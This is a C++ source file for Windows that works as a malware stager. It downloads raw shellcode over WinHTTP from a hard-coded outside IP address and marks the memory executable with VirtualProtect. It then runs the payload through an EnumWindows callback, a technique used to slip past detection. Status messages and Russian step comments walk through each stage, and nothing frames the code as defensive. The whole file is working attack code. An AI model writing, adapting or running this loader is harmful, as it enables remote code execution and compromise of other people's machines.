#include <windows.h>
#include <winhttp.h>
#include <iostream>
#include <vector>

#pragma comment(lib, "winhttp.lib")

std::vector<BYTE> DownloadFile(const wchar_t* server, int port, const wchar_t* path) {
    std::vector<BYTE> result;

    HINTERNET hSession = WinHttpOpen(L"WinHTTP Example/1.0",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return result;

    HINTERNET hConnect = WinHttpConnect(hSession, server, port, 0);
    if (!hConnect) {
        WinHttpCloseHandle(hSession);
        return result;
    }

    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", path, NULL,
        WINHTTP_NO_REFERER,
        WINHTTP_DEFAULT_ACCEPT_TYPES, 0);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return result;
    }

    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
        WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return result;
    }

    if (!WinHttpReceiveResponse(hRequest, NULL)) {
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return result;
    }

    DWORD bytesRead = 0;
    BYTE buffer[4096];

    do {
        if (!WinHttpReadData(hRequest, buffer, sizeof(buffer), &bytesRead)) {
            break;
        }
        if (bytesRead > 0) {
            result.insert(result.end(), buffer, buffer + bytesRead);
        }
    } while (bytesRead > 0);

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);

    return result;
}

BOOL CALLBACK InjectionCallback(HWND hwnd, LPARAM lParam) {
    void (*shellcode)() = (void(*)())lParam;

    shellcode();

    return FALSE;
}

int main() {
    std::cout << "[*] Starting payload downloader..." << std::endl;

    const wchar_t* server = L"31.44.0.193";
    int port = 8080;
    const wchar_t* path = L"/shellcode.bin";

    std::vector<BYTE> shellcode = DownloadFile(server, port, path);

    if (shellcode.empty()) {
        std::cout << "[!] Failed to download shellcode!" << std::endl;
        std::cout << "[*] Make sure server is running: python -m http.server 8080" << std::endl;
        return 1;
    }

    std::cout << "[+] Downloaded " << shellcode.size() << " bytes" << std::endl;

    LPVOID pMemory = VirtualAlloc(NULL, shellcode.size(),
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE);

    if (!pMemory) {
        std::cout << "[!] VirtualAlloc failed: " << GetLastError() << std::endl;
        return 1;
    }

    std::cout << "[+] Memory allocated at: 0x" << std::hex << pMemory << std::endl;


    memcpy(pMemory, shellcode.data(), shellcode.size());
    std::cout << "[+] Shellcode copied to memory" << std::endl;

    // ============================================
    // ШАГ 4: Меняем защиту памяти на исполняемую
    // ============================================
    DWORD oldProtect;
    if (!VirtualProtect(pMemory, shellcode.size(),
        PAGE_EXECUTE_READWRITE, &oldProtect)) {
        std::cout << "[!] VirtualProtect failed: " << GetLastError() << std::endl;
        VirtualFree(pMemory, 0, MEM_RELEASE);
        return 1;
    }

    std::cout << "[+] Memory protection changed to PAGE_EXECUTE_READWRITE" << std::endl;

    // ============================================
    // ШАГ 5: Выполняем шеллкод через callback
    // ============================================
    std::cout << "[*] Executing shellcode via EnumWindows callback..." << std::endl;

    // Передаём указатель на шеллкод как lParam
    EnumWindows((WNDENUMPROC)InjectionCallback, (LPARAM)pMemory);

  
    VirtualFree(pMemory, 0, MEM_RELEASE);
    std::cout << "[+] Memory freed" << std::endl;

    return 0;
}
